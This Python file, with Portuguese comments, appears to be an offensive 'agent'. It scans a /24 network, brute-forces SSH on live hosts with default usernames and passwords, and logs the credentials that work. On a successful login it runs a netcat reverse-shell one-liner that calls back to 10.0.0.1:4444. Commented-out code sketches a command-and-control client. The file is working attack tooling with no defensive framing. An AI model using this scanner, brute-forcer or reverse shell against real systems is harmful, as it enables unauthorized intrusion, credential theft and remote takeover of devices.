import paramiko
from datetime import datetime
from icmplib import ping
#from router_login import usernames, passwords - não vamo usar isso por enquanto

# realiza o brute force SSH em um host específico
def ssh_brute_force(host, username, passwordList):
    for password in passwordList:
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(host, username=username, password=password)
            
            horario = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            mensagem = f"Autenticação SSH bem-sucedida! Usuário: {username}, Senha: {password} às {horario}"

            with open("agent.log", "a", encoding="utf-8") as arquivo:
                arquivo.write(f"{mensagem}\n")
            
            print(mensagem)

            comandoReverse = "mkfifo /tmp/f; cat /tmp/f | bash -i 2>&1 | nc 10.0.0.1 4444 > /tmp/f"
            stdin, stdout, stderr = client.exec_command(comandoReverse)
            
            client.close()
            return host, password
        except paramiko.AuthenticationException:
            mensagem = f"Falha na autenticação SSH. Usuário: {username}, Senha: {password}"
            with open("agent.log", "a", encoding="utf-8") as arquivo:
                arquivo.write(f"{mensagem}\n")
            print(mensagem)
            continue
    return None, None

def scanNetwork(network):
    faixaIP = [network + "." + str(i) for i in range(1, 255)]
    username = ["admin", "root", "user"]
    passwordList = ["admin", "password", "123456", "root", "toor", "guest"]

    for ip in faixaIP:
        if ping(ip, count=1, timeout=1).is_alive:
            print(f"Dispositivo ativo encontrado: {ip}")
            for user in username:
                    host, senha = ssh_brute_force(ip, user, passwordList)
                    if host and senha:
                        print(f"Dispositivo vulnerável encontrado! IP: {host}, Senha: {senha}")
                        break

# def gerar_combinacoes():
#     for username in usernames:
#         for password in passwords:
#             yield username, password


# def conectar_servidor():
#     """Estabelece conexão com o servidor"""

#     cliente = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

#     try:
#         cliente.connect((SERVER_HOST, SERVER_PORT))
#         print("[AGENT] Conectado ao servidor.")

#         registrar_evento("Conexão estabelecida com o servidor.")

#         return cliente

#     except ConnectionRefusedError:
#         print("[AGENT] Servidor não está disponível.")
#         return None

#     except OSError as erro:
#         print(f"[AGENT] Erro de conexão: {erro}")
#         return None


# def receber_comandos(cliente):
#     """Recebe mensagens do servidor"""

#     try:
#         while True:
#             dados = cliente.recv(4096)

#             if not dados:
#                 print("[AGENT] Servidor encerrou a conexão.")
#                 break

#             mensagem = dados.decode("utf-8")

#             print(f"[C2] Mensagem recebida: {mensagem}")

#             registrar_evento(f"Mensagem recebida: {mensagem}")

#     except OSError as erro:
#         print(f"[AGENT] Erro de comunicação: {erro}")

#     finally:
#         cliente.close()


# def main():
#     cliente = conectar_servidor()

#     if cliente is None:
#         return

#     receber_comandos(cliente)


# if __name__ == "__main__":
#     for usuario, senha in gerar_combinacoes():
#         print(f"Usuário: {usuario} | Senha: {senha}")
#     main()
